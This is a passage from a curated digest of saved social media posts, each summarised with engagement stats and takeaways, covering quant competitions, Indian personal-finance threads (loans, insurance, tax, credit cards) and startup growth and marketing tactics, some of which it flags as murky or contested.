  - **Essence:** Akhilesh recaps the Graviton Crucible Challenge: Phase 1 was an individual runtime challenge at the IIT Delhi campus — no maps, no hints, pure logic, C++ and system design — where the top 100 formed the 'Inner Circle', then Phase 2 was the offline arena where he took 1st in BrainBlitz, a rapid-fire 100+ participant quiz on math, probability, statistics, C++ and finance, and 1st with his teammate in the live trading round after climbing from 5th to 1st by adjusting strategy to news cycles. He also praises the masterclasses as a major highlight. The post has 120 reactions and no visible comments.
  - **Takeaway:** A inside look at a top Indian quant competition's format (systems challenge → quiz → live trading) and what actually won the trading round.
  - 🏷 quant-competition, trading-challenge, iit-delhi, trading-strategy, quant-careers
- **[IMC Prosperity 4 is starting: everything we used to place 2nd in the US](https://www.linkedin.com/feed/update/urn:li:activity:7447297172456472577)** ⭐  
  `Carter Tran` · `2026-04-07` · `♥406 · 191 comments · 7 reposts`
  - **Essence:** With IMC Prosperity 4 opening, Carter shares his team's full 2nd-in-the-US toolkit: a doc on manual trading tactics, algo ideas and competition strategy, all their bots and infra as a repo, a ramp-up guide for newcomers, and an extended breakdown sent by email to anyone who comments theirs. He distills what mattered more than expected — reading bot behavior beats building complex models, understanding simulation dynamics beats tuning hyperparameters, and iteration speed beats perfect strategies. The comments are largely people dropping emails or typing 'Prosperity' to receive the links, which explains 191 comments against 406 reactions.
  - **Takeaway:** A complete, battle-tested starting point for IMC Prosperity 4 — plus three prioritization lessons that transfer to any competitive algo/quant setting.
  - **Try it:** [lnkd.in/ggq-b5sW](https://lnkd.in/ggq-b5sW) · [lnkd.in/g8xfpwMJ](https://lnkd.in/g8xfpwMJ) · [lnkd.in/gaUq99N5](https://lnkd.in/gaUq99N5) · [lnkd.in/gAdjNQk7](https://lnkd.in/gAdjNQk7)
  - 🏷 imc-prosperity, algo-trading, competition, trading-bots, quant
- **[QuantBook 2nd edition: 91-page quant finance compilation from IIT Kharagpur](https://www.linkedin.com/feed/update/urn:li:activity:7440359526177853440)** ⭐  
  `Quant Club, IIT Kharagpur` · `2026-03-19` · `♥330 · 3 comments · 22 reposts`
  - **Essence:** The Quant Club at IIT Kharagpur releases the second edition of QuantBook, a 91-page compilation across five parts running from intuitive quant (behavioral finance) through applied models like portfolio optimization to mathematical and stochastic finance, deliberately going beyond standard explanations with clearer intuition and small extensions to usual implementations. The stated goal is making niche quant concepts accessible and sparking curiosity about the field. Replies are brief praise plus one external link drop, while 22 reposts and 330 reactions show the audience is mostly distributing the PDF itself.
  - **Takeaway:** A free, student-authored 91-page quant finance reader — a lighter on-ramp to stochastic/portfolio material than the standard textbook canon.
  - 🏷 quant-finance, ebook, portfolio-optimization, stochastic-finance, learning-resource
- **[Gold-silver ratio study: when the ratio runs past +1σ, silver outperforms](https://www.linkedin.com/feed/update/urn:li:activity:7438809888224546816)**  
  `Sid Chandra` · `2026-03-15` · `♥11`
  - **Essence:** Sid shares a small quantitative study of the gold-silver ratio using daily futures data: long-run mean near 73 with a standard deviation around 14, current ratio around the 20th percentile of history, and the key findings that extreme deviations persist far longer than simple mean-reversion assumes, while ratios above +1σ have historically preceded stronger silver returns over the following 30-90 trading days. His conclusion is that the ratio does revert but the adjustment is slow and unpredictable — 'equilibrium is real, patience is the price of convergence' — and he links the code and analysis. There are no replies and only 11 reactions, so the value is entirely in the method and repo.
  - **Takeaway:** A small, honestly-scoped commodity study with publishable findings and open code — a good template for 'tiny quant study' content.
  - **Try it:** [github.com/sidchandra9087/gold-silver-ratio-study](https://github.com/sidchandra9087/gold-silver-ratio-study)
  - 🏷 gold-silver-ratio, commodities, quantitative-study, mean-reversion, python

</details>

<a id="personal-finance-money"></a>

## Personal Finance & Money (9)

<details><summary><b>Show 9 entries</b> — Credit cards, loans, insurance, investing, stocks/gold/crypto money matters, taxes, frugality, income ideas</summary>

- **[InsiderWave: app that tracks politicians' financial disclosures](https://x.com/legen_eth/status/2057867757404688900)**  
  `legen` · `2026-05-22` · `12 replies · 16 reposts · 215 likes · 58.9K views · 739 …`
  - **Essence:** legen started from the House clerk's financial disclosure filings and built an app that makes tracking them easier and notifies you when new disclosures are out - InsiderWave. His thread adds Apple and Google Play download links and investing advice: stay patient, don't go all in, have money to buy dips, think long term. Replies ask why anyone should trust the app, report a broken link, ask which politicians he copies and how he picks them; 215 likes and 739 bookmarks.
  - **Takeaway:** A retail-investing tool built on public congressional disclosures - a useful reference for copy-trading product ideas.
  - **Try it:** [insiderwave.app](https://insiderwave.app) · [apps.apple.com/us/app/insiderwave/id6738753987](https://apps.apple.com/us/app/insiderwave/id6738753987) · [play.google.com/store/apps/details?id=app.insiderwav …](https://play.google.com/store/apps/details?id=app.insiderwave.mobile)
  - 🏷 investing, congressional-trading, fintech-app, disclosures
- **[70+ subscriptions free (or heavily discounted) if you're a 'student'](https://x.com/0x_kaize/status/2032527256355221954)**  
  `kaize` · `2026-03-13` · `144 replies · 1.5K reposts · 13.7K likes · 8.4M views · …`
  - **Essence:** kaize's X article '70+ Free Subscriptions - Become a Student' claims almost everything is free and some offer crazy discounts - you can become a student, study, and use all the services without even attending classes. Community notes push back: Vercel Pro is not included in the GitHub student pack, and the article's header image shows a Claude logo with no Claude subscription mentioned anywhere in the article. No reply discussion is captured; the post does 1.4K reposts, 13.7K likes, 30.7K bookmarks and 8.3M views.
  - **Takeaway:** A viral student-discount listicle - the community notes flag it as padded, a good lesson in engagement-driven content.
  - 🏷 student-discounts, free-stuff, savings, listicle
- **[Own 1 share, get discounts: IHCL 25%, Metro 15%, Raymond 10%](https://x.com/CapitalLens_/status/2021605380556574788)**  
  `Pratham` · `2026-02-11` · `28 replies · 108 reposts · 1.2K likes · 153.2K views · 1K …`
  - **Essence:** Pratham lists shareholder perks in India for holding just one share: 25% off at IHCL hotels, 15% at Metro, 10% at Raymond stores, and a packet of sugar from Ugar Sugar. Replies add Titan (Tanishq, Titan Eye), warn that discount coupons usually land in spam or promotions and are hard to claim on searching, note record-date and minimum-hold conditions in the AGM terms, mention Hawkins' 20-25% discount, and one argues freebies don't build wealth - ownership does; 1,183 likes and 1,025 bookmarks.
  - **Takeaway:** A fun, money-saving shareholder-perk list with the important caveats (record date, minimum holding) in the replies.
  - 🏷 shareholder-perks, india, stocks, discounts
- **[Dividends taxed at 52% vs capital gains 14.95% - the VC arbitrage](https://x.com/Nithin0dha/status/1985316723533435191)** ⭐  
  `Nithin Kamath` · `2025-11-03` · `279 replies · 918 reposts · 5.9K likes · 1.2M views · 3K …`
  - **Essence:** Nithin Kamath lays out the Indian tax asymmetry: taking money out of a business as dividends costs an effective 52% (25% corporate tax + 35.5% personal income) versus 14.95% through capital gains - so investors minimize corporate tax by showing minimal profits or losses, burn cash to build a growth narrative, then sell shares at a higher valuation while paying far less tax (spending also makes it harder for competitors to survive; India's R&D is 0.7% of GDP). He argues VCs are essentially playing a tax arbitrage game, which is why so few VC-backed listings show profit. Replies push back - Ashneer Grover says by that logic all investors should hold for dividends instead of selling, others …
  - **Takeaway:** The clearest explanation of why Indian startups treat profit as optional - essential context for IPO investing.
  - 🏷 taxation, dividends, capital-gains, venture-capital, india
- **[Close an Axis Bank credit card without hurting your CIBIL](https://x.com/credofly/status/1934504518303293579)**  
  `Credofly` · `2025-06-16` · `9 replies · 34 reposts · 207 likes · 56.9K views · 831 …`
  - **Essence:** Credofly's thread walks through closing an Axis Bank credit card without harming your credit score: email pno@axisbank.com with the subject line naming the last 4 digits, then a full copy-paste template requesting formal closure, settlement of any pending dues, and confirmation that the credit report reflects the closure as 'Closed at Customer Request', plus key tips to protect your CIBIL. The only reply asks for the same for HDFC; 207 likes and 831 bookmarks on 56.9K views.
  - **Takeaway:** An actionable, template-backed process for cancelling an Indian credit card cleanly - heavily saved.
  - 🏷 credit-card, cibil, axis-bank, india, personal-finance
- **[Retiree with 22L needs 10k/month: HDFC fund, SCSS and FD split](https://x.com/datta_arvind/status/1982800061567316371)** ⭐  
  `Arvind Datta` · `2025-10-27` · `46 replies · 186 reposts · 1.8K likes · 405.9K views · 2.4K …`
  - **Essence:** Arvind Datta answers a query about a 60-year-old with 22 lakh who needs 10,000 rupees a month: park 15L in HDFC Balanced Advantage Fund's monthly dividend option (about 9,700/month at 0.25 per unit), park 5L in SCSS, and keep 2L in a bank FD for emergencies - replying to a suggestion built around SCSS. The original poster answers that equity volatility would be hard for a conservative investor even with the numbers, and another commenter asks him for retirement planning help by DM; 1,754 likes and 2,371 bookmarks on 405K views.
  - **Takeaway:** A real retirement-income allocation debate (dividend MF versus SCSS) with the conservative-investor pushback included.
  - 🏷 retirement, india, mutual-funds, scss, income-planning
- **[Early insurance claim approved: customer paid Rs1 out of pocket](https://x.com/NIKHILLJHA/status/1966794622593851634)**  
  `Nikhil Jha` · `2025-09-13` · `71 replies · 670 likes · 68.6K views`
  - **Essence:** OP recounts a successful early claim: a customer bought a Rs25L Niva Bupa policy in March 2025, then needed a nerve-ballooning procedure; early claims are normally rejected and pushed to reimbursement, but his team escalated to top management, who reviewed and accepted it, so the customer paid just Re1. His self-thread says his firm has built insurer claim-support channels for exactly this and that companies don't give cashless in early claims. Replies split between praise for the advisor and outrage - 'if the claim was genuine why approach top management?' - with commenters arguing social media pressure is what actually moves insurers.
  - **Takeaway:** Insightful look at how Indian health claims really get paid; the 'why is this not corruption' debate is the value.
  - 🏷 health insurance, claims, niva bupa, india finance, consumer rights
- **[Car-loan trick: lock 10 lakh in an FD and borrow 9 lakh as an overdraft instead](https://x.com/Mr_Vivekji/status/2113100715476516881)**  
  `VIVEK` · `2026-10-21` · `52 replies · 53 reposts · 435 likes · 682 bookmarks · 73.8K …`
  - **Essence:** Vivek argues that if you have 10 lakh in the bank you should not take a car loan. Keep the 10 lakh in an FD for 7 years at 6%, take a 9 lakh overdraft at 7%, and buy the car. His figures: FD maturity 15.17 lakh rupees, overdraft EMI 13,583 for 84 months, interest earned 5.17 lakh, interest paid 2.41 lakh, total gain 2.76 lakh. He says car loans carry higher rates and processing fees, while an overdraft costs about 1% more than the FD rate with no processing charge. The post quotes a debate on whether to take a loan when you can pay cash. Replies push back: you lose the liquidity that is the point of an FD, you pay interest on your own money while the FD interest is taxed, and many people …
  - **Takeaway:** An interesting structure with real trade-offs: liquidity, tax on FD interest and a modest gain. Check the numbers with your own bank.
  - 🏷 fd, overdraft, car-loan, india-finance
- **[Axis Bank inflated my education loan by ₹6.88 lakhs overnight during complaint](https://www.reddit.com/r/CreditCardsIndia/comments/1sscc7m/axis_bank_inflated_my_education_loan_by_688_lakhs/)** ⭐  
  `u/davidben09` · `2026-04-22` · `↑410 · 34 comments`
  - **Essence:** OP documents a ₹25 lakh Axis education loan where 54 EMIs were paid with zero overdue, yet on foreclosure the branch quoted ₹6.88 lakhs more after a 27.02.2026 batch operation re-booked all instalments back to 2022, added 50+ offsetting entries, jumped outstanding from ₹13,08,775 to ₹19,97,037 and silently extended tenure from 138 to 158 months — all while his complaint was open. Replies confirm a pattern: PNB and UBI borrowers describe identical education-loan misreporting that was resolved only after RBI Lokpal complaints, one says 'Axis is well known for crap like this', and others hand him a concrete escalation path (ombudsman, appellate authority, specific RBI email IDs like …
  - **Takeaway:** A fully documented case of loan-balance manipulation plus the exact RBI escalation ladder and email addresses other borrowers used to win — a consumer-finance playbook.
  - 🏷 education-loan, axis-bank, rbi-ombudsman, cibil, consumer-rights

</details>

<a id="startups-product-marketing"></a>

## Startups, Product & Marketing (66)

<details><summary><b>Show 66 entries</b> — Founder content, growth/marketing tactics, product building, YC/startup programs, side projects, launch strategies</summary>

- **[Technical writer pitch riding on a 'get your website cited by AI tools' article](https://x.com/Tech_girl/status/2105727717077405869)**  
  `Mari` · `2026-09-30` · `2 likes · 39.2K views · 11 bookmarks`
  - **Essence:** Mari uses her own article 'How to Get Your Website Cited by AI Tools' as a quote-tweet to pitch technical-writing services (DM or email). The quoted article's advice: make your website easy to find, read and use as a source, and first check whether AI tools already surface your pages, then fix access. No replies; 39K views from 11 bookmarks and 2 likes.
  - **Takeaway:** Saves the 'cited by AI tools' checklist angle (AEO/GEO) - the emerging SEO play for getting pages referenced in LLM answers.
  - 🏷 ai-seo, aeo, technical-writing, content-marketing
- **[tldraw answers try.cloudflare.com with its own try.tldraw.com](https://x.com/tldraw/status/2101674426987090195)**  
  `tldraw` · `2026-09-19` · `47 replies · 81 reposts · 1.3K likes · 477.6K views · 1.4K …`
  - **Essence:** tldraw quote-tweets Siddhartha's 'This is cool https://try.cloudflare.com' with the same line pointing at https://try.tldraw.com, joining the wave of one-line AI-built landing pages. His thread jokes it wasn't very many tokens - he was making shitty landing pages before Claude and they stole from him. Replies praise the design and utf8 company logos, joke the sites cost tens of minutes and thousands of tokens to create, and one calls it Claude slop; 1,341 likes and 477K views.
  - **Takeaway:** A neat example of the try.[yourproduct].com AI-landing-page trend - cheap viral launch copy.
  - **Try it:** [try.tldraw.com](https://try.tldraw.com) · [try.cloudflare.com](https://try.cloudflare.com)
  - 🏷 landing-pages, growth, tldraw, viral-launch
- **['Nobody has a better personal website than mine' - 1.3M views](https://x.com/AskYoshik/status/2096953802926784795)**  
  `Yoshik` · `2026-09-07` · `310 replies · 166 reposts · 2.2K likes · 1.3M views · 2.6K …`
  - **Essence:** Yoshik quote-tweets Benji Taylor's line that 'a personal website should feel like you've briefly left the rest of the internet' and flexes his own site (yoshik-pc.vercel.app) as the best personal website. No discussion was captured (original discussion unavailable: tweet thread fetch failed), and the post still does 2,237 likes, 2,632 bookmarks and 1.3M views.
  - **Takeaway:** Viral benchmark for personal-site ambition - the quoted design principle is the keepable bit.
  - **Try it:** [yoshik-pc.vercel.app](https://yoshik-pc.vercel.app)
  - 🏷 personal-website, portfolio, web-design, viral
- **[Entity Stacking: sameAs schema beats 300 junk directory listings](https://x.com/tarasshyn/status/2091954190067363888)** ⭐  
  `Taras` · `2026-08-24` · `30 replies · 54 reposts · 1.3K likes · 97.4K views · 2.7K …`
  - **Essence:** Taras shares Charles Floate's Entity Stacking trick: put your profiles in your Organization schema's sameAs array so Google understands who you are far better than with 300 junk directory listings - and it's free. His thread calls it foundational and offers a tiny repo with the snippet. Replies ask how much it actually helps, whether you must also create the profiles first, whether to include Spotify and podcast platforms, and one says Claude did it to their website yesterday; 1,310 likes and 2,683 bookmarks.
  - **Takeaway:** A heavily-saved, zero-cost SEO win (sameAs schema) - a quick implementable tactic for entity search.
  - 🏷 seo, schema-markup, entity-seo, digital-marketing
- **['If your landing page doesn't fit in a tweet, you're doing it wrong'](https://x.com/simonklee/status/2089631037034750224)**  
  `Simon Klee` · `2026-08-18` · `21 replies · 19 reposts · 784 likes · 40.4K views · 275 …`
  - **Essence:** Simon Klee's one-liner: if your landing page doesn't fit in a tweet, you're doing it wrong. His thread jokes about the pedantic reply - 'actually it's one and a half tweets' - and that love hurts. Replies tease the contradiction, and two people rave about the new layout, especially the blue version under the theme toggle; 784 likes and 275 bookmarks on 40K views.
  - **Takeaway:** Punchy positioning advice (the landing-page-as-one-tweet test) plus evidence the redesign landed well.
  - 🏷 landing-pages, positioning, copywriting, product-marketing
- **['$100k MRR waiting' - vibe-code a palm-reading app with a viral hook](https://x.com/JamesonCamp/status/2048556328210297025)** ⭐  
  `James Camp 🛠,🛠` · `2026-04-27` · `93 replies · 77 reposts · 1.9K likes · 374.6K views · 3.4K …`
  - **Essence:** James Camp says $100k MRR is waiting for someone willing to put in the work: vibe-code a mobile app for palm reading, create a viral component like sharing it with your bf/best friend, make it free to use but $2.99/month to compare with someone else, and notes half the palm reading is ... The quoted post from Linus Ekenstam shows GPT Image-2 doing palm reading with a full prompt, with reader context warning that uploading palm photos shares extractable fingerprints and other unchangeable biometric data (CNN and FTC links). No discussion was captured (original discussion unavailable: tweet thread fetch failed); 1,917 likes, 3,392 bookmarks and 374K views.
  - **Takeaway:** A concrete viral-monetization template (free share loop plus 2.99/mo comparison upsell) - with the biometric-privacy landmine attached.
  - 🏷 side-project, vibe-coding, monetization, viral-loop, privacy
- **[papercode.in crosses 2.5k users](https://x.com/cneuralnetwork/status/2022173750977081349)**  
  `neural nets.` · `2026-02-13` · `3 replies · 27 reposts · 496 likes · 13.8K views · 237 …`
  - **Essence:** neural nets. celebrates papercode.in reaching 2.5k users (a paper-to-code learning site). Replies include a shout-out to a contributor, congratulations, and a request to deploy a Recursive Learning Model; 496 likes and 237 bookmarks on 13.8K views.
  - **Takeaway:** A small but clean indie-project milestone post - a template for low-effort launch updates that still earn saves.
  - **Try it:** [papercode.in](https://papercode.in)
  - 🏷 indie-hacker, milestone, paper-to-code, side-project
- **[Validate by NOT building: landing page + waitlist first](https://x.com/Layton_Gott/status/2019239488212578440)** ⭐  
  `Layton Gott` · `2026-02-05` · `541 replies · 514 reposts · 10.1K likes · 422.1K views · …`
  - **Essence:** Layton's validation playbook: don't build the product - make a landing page, describe the problem it solves, add a 'join waitlist' button; if nobody signs up you just saved yourself 3 months. His thread agrees that people market things for roughly that long before giving up because the problem was never validated. Replies add the caveat: TJ built a page, got 60+ signups, spent 4-5 months building, and then nobody used or paid for it - arguing monetization should start from day one - while another says no MVP should take 3-4 days; 10,066 likes and 2,709 bookmarks.
  - **Takeaway:** Classic validation advice with the perfect rebuttal in replies (waitlist signups are not payment) - both halves worth saving.
  - 🏷 product-validation, mvp, waitlist, startup, lean
- **[Agent that builds landing pages for new Google Maps businesses](https://x.com/kuberdenis/status/2015721648293372067)** ⭐  
  `Denislav Gavrilov` · `2026-01-26` · `27 replies · 68 reposts · 1.9K likes · 149.9K views · 2.2K …`
  - **Essence:** Denislav floats a business idea: an agent that checks newly registered Google Maps businesses daily, finds their email, creates 20 variations of a static landing page (10 Claude Code, 10 Codex), hosts them on a company subdomain and emails them to the owner. His thread says he won't do it, but his friend got a cold email from an SMB asking 400 EUR/year for an awful static website, so he claude-coded 10 variations, hosted on Cloudflare Pages with a GitHub agent making changes from labeled issues and auto-deploying previews - 'she's now a proud website owner'. Replies split: someone's already building it, email deliverability will be brutal, one calls it a horrible idea, others reframe it as …
  - **Takeaway:** A viral, morally murky automation-agency idea - the reply debate maps the go-to-market and deliverability walls.
  - 🏷 business-idea, cold-outreach, automation, claude-code, agency
- **[The Soham Parekh cold email everyone still copies](https://x.com/Abhinavstwt/status/2005979663156604952)**  
  `Abhinav` · `2025-12-30` · `65 replies · 175 reposts · 3.6K likes · 213.6K views · 5.1K …`
  - **Essence:** Abhinav says he still uses this as a reference while cold emailing - an email by the 'goated' Soham Parekh (the email itself is in the attached image). His thread adds 'use proof of work then ;)'. Replies say you need this level of experience even to cold email like that, and one asks to pin the viral post; 3,602 likes and 5,069 bookmarks on 213K views.
  - **Takeaway:** The de facto reference cold email people in tech are copying - the proof-of-work framing is the takeaway.
  - 🏷 cold-email, outreach, career, template
- **[How I find $1M business ideas by mining Reddit](https://x.com/hridoyreh/status/1968616069418909799)** ⭐  
  `Hridoy Reh` · `2025-09-18` · `128 replies · 6.7K likes · 806.2K views`
  - **Essence:** OP claims the way to find million-dollar ideas is to mine Reddit for problems people keep asking about but nobody has solved, since fully validating one such problem becomes a company; his self-thread adds that he loves Reddit for easy SEO wins and that, as always, the best marketer wins. Replies give the concrete hack - post 'is there some tool for X?', then edit the post later to say 'I tried {product} and it worked great' when it gains traction - while skeptics counter that a million people do the same thing and it's better to hunt hard-to-find hidden problems.
  - **Takeaway:** Classic idea-mining thread; the Reddit edit-to-promote trick in replies is the actionable nugget.
  - 🏷 idea validation, reddit, seo, indie hacking, growth
- **[Sell 'lifetime' clones of overpriced SaaS on AppSumo](https://x.com/CEOLandshark/status/1951018530536825309)** ⭐  
  `Pyrate` · `2025-07-31` · `12 replies · 1.4K likes · 206.6K views`
  - **Essence:** OP's advice for broke technical people: clone an overpriced product like ManyChat and sell it lifetime - ideally $297, not $1000 - give affiliates 30%, and launch on AppSumo-type sites rather than building another forgettable indie-hacker app; he adds a second play, outsourcing menial tasks you do at a $3/hour valuation to Indian devshop owners who are worse at them. Replies say lifetime deals have been some of their best software investments, but push back that the problem is never the product, it's marketing, that classic lifetime deals shut down months later, and that server and update costs are exactly why subscriptions exist.
  - **Takeaway:** Contrarian AppSumo lifetime-deal playbook plus the strongest objections to it, in one thread.
  - 🏷 lifetime deals, appsumo, indie hacker, monetization, marketing
- **[$47K/mo TikTok faceless-video n8n automation (kept secret)](https://x.com/paoloanzn/status/1930328755907559696)**  
  `4nzn` · `2025-06-04` · `2K replies · 4.6K likes · 762.3K views`
  - **Essence:** OP teases a guarded n8n workflow used by a creator earning $47K a month: it generates Peter Griffin and Stewie conversations, clones their voices with AI, overlays them on Minecraft parkour gameplay, adds perfectly timed subtitles and renders upload-ready videos - brain-rot formats supposedly pulling 10M+ views, with faceless channels claiming $15K-$50K monthly. He frames the background gameplay plus AI dialogue as deliberate dopamine manipulation, and his only follow-up teases people still asking for the workflow. The post drew 1,967 replies but just 4,581 likes - a signature bait-driven funnel.
  - **Takeaway:** Case study in AI-content farming and engagement bait; treat the revenue numbers as marketing.
  - 🏷 ai automation, n8n, faceless content, tiktok, creator economy
- **[Stripe absent from India? 4 payment gateway options](https://x.com/frog_omo/status/1920748996273865031)**  
  `Amit | Frogomo | AI 🐸` · `2025-05-09` · `17 replies · 227 likes · 17K views`
  - **Essence:** Answering a reply that asks what to use for Indian and global users since Stripe isn't available in India, OP compares Razorpay (best local option, 98.2% uptime, solid dashboard), DodoPayments (underrated for international-to-India, quoted at 1.9% + Rs3), PayU (enterprise-grade but clunky API) and Cashfree (decent for recurring billing), and says his costliest mistake was building payment logic into the core app. In the follow-up he admits he misquoted DodoPayments' rate - it actually charges 4% + 40 cents - which two replies independently correct, while others ask about Paddle and whether Razorpay works outside India.
  - **Takeaway:** Handy India gateway shortlist; the fee correction in-thread is a good reminder to verify pricing claims.
  - 🏷 payments, razorpay, stripe alternative, india saas, billing
- **[Charge $20K-$50K per DeepSeek R1 fine-tuning job](https://x.com/cjzafir/status/1881708227580318090)** ⭐  
  `CJ Zafir` · `2025-01-21` · `92 replies · 2.8K likes · 348.5K views`
  - **Essence:** OP argues fine-tuning is a blue-ocean service business: DeepSeek R1 is the first open-source model that is consistently good on local servers, so charge companies $20K-$50K per job. His self-thread adds that posting process, limitations and step-by-step guides on X and YouTube floods you with inbound clients, that you deploy the 400GB model on clients' internal servers rather than cloud (with enough GPUs/VRAM), that a wave of wrapper agents is coming, and even floats fine-tuning on business-outcome data to predict which companies will flop. Replies counter that the hard part is finding companies to sell to, that bad fine-tuners blame the base model (data is the real blocker), that hosting …
  - **Takeaway:** Popular agency-revenue playbook paired with the honest objections about sales and data.
  - 🏷 fine-tuning, deepseek, ai agency, b2b services, monetization
- **[How I'd promote my startup with 0 followers (Part 3)](https://x.com/natiakourdadze/status/1879565960098832641)** ⭐  
  `Natia Kurdadze` · `2025-01-15` · `28 replies · 702 likes · 130.8K views`
  - **Essence:** OP's seven-step zero-audience promotion plan: auto-submit to 100 business directories via boringlaunch.com for initial traffic; win clients with Lemlist's LinkedIn voice outreach (filter ICPs by title/location, automate connection requests); mine the Facebook Ads Library for people who commented on competitor ads and DM them; find micro-influencers with Eezycollab's free trial by engagement rate; drop thoughtful advice plus your link in Hacker News comments (unlike posts, comments allow links); warm up Reddit leads from big niche communities with a non-spammy opener; and a pitch for her paid startup accelerator. One reply recommends getseer.com for the same social-listening angle since X …
  - **Takeaway:** Very actionable growth-hack stack with several concrete tools named - a classic bookmark.
  - **Try it:** [boringlaunch.com](https://boringlaunch.com) · [eezycollab.com](https://eezycollab.com) · [http://news.ycombinator.com](http://news.ycombinator.com) · [spaceleads.lemonsqueezy.com/buy/06a20802-1b7a-4be9-8 …](https://spaceleads.lemonsqueezy.com/buy/06a20802-1b7a-4be9-8382-485fb2d30405)
  - 🏷 growth marketing, lead gen, directories, cold outreach, startup launch
- **[4 marketing strategies with 1 product, 0 audience, $0](https://x.com/marclou/status/1787501337699315768)** ⭐  
  `Marc Lou` · `2024-05-06` · `55 replies · 1.5K likes · 330.7K views`
  - **Essence:** OP lays out the four channels he uses to get customers with no audience and no budget: (1) launch platforms - Product Hunt, Reddit, Hacker News - where the headline is 80% of a successful launch and AI directories are worth listing on; (2) cold outreach - which got him his first dollar online and a SaaS to $4,000 MRR - requiring personalised, benefit-oriented, five-sentence-max messages and working best for high-ticket or B2B, with niche newsletters as outreach at scale; (3) building an audience - pick the platform matching your medium, build cool stuff, learn the platform's code from successful creators, respect people's time, and find your signature; the fourth is cut off in the capture. …
  - **Takeaway:** Evergreen zero-budget GTM playbook - useful as a launch checklist skeleton.
  - 🏷 marketing, product hunt, cold outreach, audience building, indie saas
- **[Idea: a site listing the 20 textbooks per field](https://x.com/k7agar/status/1787071686396747878)** ⭐  
  `atharva ☆` · `2024-05-05` · `92 replies · 8K likes · 2M views`
  - **Essence:** Quoting 'you're only about twenty textbooks behind the most cracked person you know', OP says someone should build a website that lists the 20 textbooks that put you ahead of 99% of people in a field, then follows up with 'dm me if you want this to be a thing'. Replies point out existing attempts - a five-books-per-topic site, a helpful book list, and blogs rather than textbooks - effectively mapping the competition for the idea.
  - **Takeaway:** A validated side-project idea with demand signals and prior art already in the replies.
  - 🏷 product idea, side project, textbooks, curated lists
- **[$3K-$10K websites in 7 days using templates](https://x.com/malisauskasLT/status/1782664449402224782)** ⭐  
  `Erikas Mališauskas` · `2024-04-23` · `57 replies · 5.1K likes · 1.7M views`
  - **Essence:** OP reveals he was paid $3K-$10K to build client websites, sometimes delivered in no more than 7 days, and that now he is off client work he can stop gatekeeping and share the tools: UntitledUI as the Figma component library he used for 90% of design projects (page templates plus components, 'like LEGO for building a website'), Webflow templates since most websites share the same structure (hero, social proof, features, pricing, testimonials, blog), and Framer templates as a solid alternative to Webflow. No reply digest was captured despite 57 replies.
  - **Takeaway:** The economics of template-driven client work plus the exact toolkit used to pull it off.
  - **Try it:** [http://untitledui.com](http://untitledui.com) · [http://webflow.com/templates](http://webflow.com/templates) · [http://framer.com/templates](http://framer.com/templates/)
  - 🏷 web design, templates, freelancing, figma, webflow
- **[968 r/SideProjects launches analysed with Claude 3 Opus](https://x.com/alexanderisorax/status/1772249784251777384)** ⭐  
  `Alexander Isora, ex-maker` · `2024-03-25` · `16 replies · 645 likes · 238.8K views`
  - **Essence:** OP parsed 968 launches from Reddit's r/SideProjects (posts starting with 'I built', 'I made an alternative to', 'I created a clone of') and had Claude 3 Opus analyse them, publishing the JSON. The self-thread reports the most-clone categories - website builders (29), dev tools (26), chrome extensions (21), finance (15), self-hosted (14), habit trackers (12), AI tools (108, 10.8%) - a 69.8% B2C vs 30.2% B2B split with a plea to do B2B, plus the most boring, inspiring, least catchy and catchiest launch titles, and an offer to run reader questions through Opus.
  - **Takeaway:** Quantified snapshot of what side-project builders actually ship - useful idea-space competitive data.
  - 🏷 side projects, reddit, market research, claude, indie hackers
- **[SEO heist: 3.6M traffic stolen from a competitor with AI](https://x.com/jakezward/status/1728032634037567509)** ⭐  
  `Jake Ward` · `2023-11-24` · `853 replies · 3.7K likes · 7.9M views`
  - **Essence:** OP's case study: they exported a competitor's sitemap, turned the URLs into article titles, and generated 1,800 articles at scale with AI - 18 months later capturing 3.6M total traffic and about 490K monthly, with 489,509 in October alone. The self-thread expands the method: find the competitor (brainstorm, Ahrefs/Semrush, manual Google search), fetch their sitemap at domain/sitemap.xml, and require descriptive URLs (how-to-make-soap beats /t/1043423) so the titles map to real keywords, noting tools now automate 90% of what was manual 18 months ago.
  - **Takeaway:** Frequently cited programmatic-SEO playbook with the specific numbers behind it.
  - 🏷 seo, programmatic seo, ahrefs, content at scale, growth
- **[6 free resources to found a startup with zero capital in college](https://x.com/anshulforyou/status/1629441858911850496)**  
  `Anshul` · `2023-02-25` · `7 replies · 119 likes · 22.8K views`
  - **Essence:** OP says the common excuse that you need capital to start is wrong and shares the stack that let him found three companies in college with no capital: GitHub Student Pack (free access to paid hosting and analytics tools), Zoho Mail (five free domain mailboxes for a professional address), Freenom (a free domain for a year), AWS Free Tier plus a DigitalOcean cluster through the student pack, Notion for product management, and Miro's education plan for team collaboration. Replies say small startups mostly need skills and effort rather than capital, and add that college itself is a pool of co-founder resources.
  - **Takeaway:** Zero-budget student founder toolkit - the free tiers are the part worth re-checking today.
  - **Try it:** [http://freenom.com](http://freenom.com)
  - 🏷 student startup, free tools, github student pack, aws free tier, bootstrapping
- **[$10K in 30 days via high-ticket affiliate on Instagram](https://x.com/jeremynickmoser/status/1570079944092295170)** ⭐  
  `Jeremy Moser` · `2022-09-14` · `107 replies · 3.3K likes`
  - **Essence:** OP's plan to make $10K in 30 days on Instagram from $0 (no followers, skills, clients or connections) is high-ticket affiliate marketing with a twist: he claims to have tried 20+ online money-makers before building a 7-figure business. The method: pick an influencer whose $1k+ course sells well (or a niche with many skilled creators like Airbnb), secure a 25-50% affiliate cut by DM or email (each $1K sale = $250+), then either run a *name*clips/*name*moments account cutting their most valuable or controversial bits into short-form clips (with permission) positioning their vehicle as the right one, or build a theme page like 'airbnbauthority' repurposing the 50-100 best-performing pieces …
  - **Takeaway:** Detailed theme-page affiliate funnel - specific enough mechanics to test, with familiar hype framing.
  - 🏷 affiliate marketing, instagram, theme pages, growth, side income
- **[Pinterest views worth $5.35 per 1,000? The how-to](https://x.com/sairahul1/status/1862136420133192127)** ⭐  
  `Rahul` · `2024-11-28` · `643 replies · 45K likes · 7.5M views`
  - **Essence:** OP claims Google pays $5.35 per 1,000 views if you start a Pinterest account - scaling to $53.5 per 10K, $535 per 100K and $535,000 per 100M views - and promises the exact method 'even if you know nothing'. The captured follow-ups start the method: ask ChatGPT for the top 10 trending Pinterest niches with millions of searches (he picks home decor), check Pinterest Trends (trends.pinterest.com) for growing trends, then use getpinmaker.com to generate top trending titles for the niche, with monetisation details in the rest of the thread plus a 'surprise' at the end. No reply digest was captured beyond five conversation tweets.
